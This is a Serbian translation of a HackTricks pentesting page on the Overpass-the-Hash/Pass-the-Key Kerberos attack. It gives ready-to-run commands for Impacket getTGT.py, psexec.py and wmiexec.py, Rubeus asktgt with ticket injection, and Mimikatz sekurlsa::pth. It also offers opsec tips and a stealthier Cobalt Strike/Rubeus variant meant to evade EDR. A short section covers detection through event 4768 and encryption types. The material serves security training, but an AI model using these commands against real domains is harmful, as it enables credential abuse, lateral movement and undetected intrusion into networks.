# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass the Hash/Pass the Key

{{#include ../../banners/hacktricks-training.md}}


## Overpass the Hash/Pass the Key (PTK)

Напад **Overpass the Hash/Pass the Key (PTK)** осмишљен је за окружења у којима је традиционални NTLM протокол ограничен, а Kerberos аутентификација има предност. Овај напад користи NTLM хеш или AES кључеве корисника за захтевање Kerberos тикета, чиме се омогућава неовлашћен приступ ресурсима унутар мреже.

Строго говорећи:

- **Over-Pass-the-Hash** обично означава претварање **NT хеша** у Kerberos TGT помоћу Kerberos кључа **RC4-HMAC** .
- **Pass-the-Key** је општија варијанта у којој већ имате Kerberos кључ, као што је **AES128/AES256** , и помоћу њега директно захтевате TGT.

Ова разлика је важна у ојачаним окружењима: ако је **RC4 онемогућен** или га KDC више не подразумева, **сам NT хеш није довољан** и потребан вам је **AES кључ** (или лозинка у чистом тексту да бисте га извели).

Да би се овај напад извео, први корак је прибављање NTLM хеша или лозинке циљаног корисничког налога. Када се дође до ових података, може се прибавити тикет за доделу тикета (TGT) за тај налог, што нападачу омогућава приступ услугама или машинама за које корисник има дозволе.

Поступак се може покренути следећим командама:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

У случајевима када је потребан AES256, може се користити опција `-aesKey [AES key]`:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` подржава и захтевање **сервисног тикета директно путем AS-REQ** помоћу `-service <SPN>`, што може бити корисно када желите тикет за одређени SPN без додатног TGS-REQ-а:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

Осим тога, прибављени тикет може се користити уз разне алате, укључујући `smbexec.py` или `wmiexec.py`, чиме се проширује опсег напада.

Проблеми као што су _PyAsn1Error_ или _KDC не може да пронађе име_ обично се решавају ажурирањем библиотеке Impacket или коришћењем имена хоста уместо IP адресе, чиме се обезбеђује компатибилност са Kerberos KDC-ом.

Алтернативни низ команди помоћу алата Rubeus.exe показује још један аспект ове технике:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Ова метода прати приступ **Pass the Key** , уз нагласак на преузимању и директном коришћењу тикета за потребе аутентификације. У пракси:

- `Rubeus asktgt` сам шаље **сирови Kerberos AS-REQ/AS-REP** и **не** захтева администраторска права, осим ако желите да циљате другу сесију пријављивања помоћу `/luid` или да направите засебну помоћу `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` убацује материјал за акредитиве у сесију пријављивања и зато **приступа LSASS-у**, што обично захтева локална администраторска права или `SYSTEM` и ствара више упадљивих трагова за EDR.

Примери са алатом Mimikatz:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Да би се испоштовала оперативна безбедност и користио AES256, може се применити следећа команда:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` је релевантан јер се саобраћај који генерише Rubeus незнатно разликује од изворног Windows Kerberos саобраћаја. Имајте на уму и да је `/opsec` намењен саобраћају **AES256** ; његова употреба са RC4 обично захтева `/force`, чиме се поништава добар део сврхе јер је **RC4 у савременим доменима сам по себи јак показатељ**.

## <span class="translation-source-anchor" id="detection-notes"></span>Напомене о откривању

Сваки захтев за TGT генерише **догађај `4768`** на DC-у. У актуелним верзијама оперативног система Windows овај догађај садржи више корисних поља него што се наводи у старијим текстовима:

- `TicketEncryptionType` показује који је тип шифровања коришћен за издати TGT. Типичне вредности су `0x17` за **RC4-HMAC**, `0x11` за **AES128** и `0x12` за **AES256**.<sup>[[3]](#references)</sup>
- Ажурирани догађаји откривају и `SessionKeyEncryptionType`, `PreAuthEncryptionType` и енкрипционе типове које клијент оглашава, што помаже да се **стварна зависност од RC4** разликује од збуњујућих застарелих подразумеваних вредности.
- Појава вредности `0x17` у савременом окружењу добар је показатељ да налог, хост или резервна путања KDC-а и даље дозвољава RC4 и стога олакшава Over-Pass-the-Hash заснован на NT хешу.

Microsoft постепено смањује подразумевану употребу RC4 од безбедносних исправки за Kerberos из новембра 2022, а тренутне објављене смернице су да се **уклони RC4 као подразумевани претпостављени тип енкрипције за AD DC контролере домена до краја другог квартала 2026.** Из офанзивне перспективе, то значи да је **Pass-the-Key са AES-ом** све поузданији приступ, док ће класични **OpTH који користи само NT хеш** све чешће отказивати у ојачаним окружењима.<sup>[[3]](#references)</sup>

За више детаља о типовима Kerberos енкрипције и сродном понашању тикета, погледајте:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Прикривенија верзија

> [!WARNING]
> Свака сесија пријављивања може истовремено да има само један активан TGT, зато будите опрезни.

1. Направите нову сесију пријављивања помоћу **`make_token`** из алатке Cobalt Strike.
2. Затим помоћу Rubeus-а генеришите TGT за нову сесију пријављивања, без утицаја на постојећу.

Сличну изолацију можете постићи и помоћу самог Rubeus-а, користећи жртвену сесију **типа пријављивања 9** :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Тако се избегава замена TGT-а тренутне сесије и обично је безбедније него увозити тикет у постојећу сесију пријављивања.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Tarlogic - Kerberos (II): Како напасти Kerberos?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (GitHub репозиторијум)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Откривање и отклањање употребе RC4 у Kerberos-у](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

